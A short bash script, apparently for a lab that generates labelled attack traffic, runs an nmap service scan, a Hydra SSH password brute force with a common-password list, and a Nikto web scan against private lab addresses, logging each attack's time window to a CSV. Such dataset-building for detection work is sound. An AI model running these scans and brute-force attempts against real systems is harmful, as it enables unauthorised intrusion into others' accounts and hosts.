#!/bin/bash
set -e

OUT="/tmp/attack_windows.csv"
echo "attack_type,target_ip,source_ip,start_utc,end_utc" > "$OUT"

printf "123456\nadmin\npassword\nqwerty\nletmein\nroot\nwelcome\nLabPass2026\n12345678\nazerty\n" > /tmp/passwords.txt

echo "=== [1/3] Lancement du scan Nmap ==="
START=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
nmap -sV -p 21,22,80,443,8080 172.28.0.20 172.28.0.30 >/dev/null
END=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
echo "port_scan_nmap,172.28.0.20_172.28.0.30,172.28.0.40,$START,$END" >> "$OUT"
sleep 10

echo "=== [2/3] Lancement du brute-force SSH Hydra ==="
START=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
hydra -l labuser -P /tmp/passwords.txt -t 4 -f ssh://172.28.0.30 >/dev/null 2>&1 || true
END=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
echo "ssh_bruteforce_hydra,172.28.0.30,172.28.0.40,$START,$END" >> "$OUT"
sleep 10

echo "=== [3/3] Lancement du scan Web Nikto ==="
START=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
nikto -h http://172.28.0.20 -maxtime 45s >/dev/null 2>&1 || true
END=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
echo "web_scan_nikto,172.28.0.20,172.28.0.40,$START,$END" >> "$OUT"

echo "Terminé. Fenêtres d'attaques enregistrées :"
cat "$OUT"
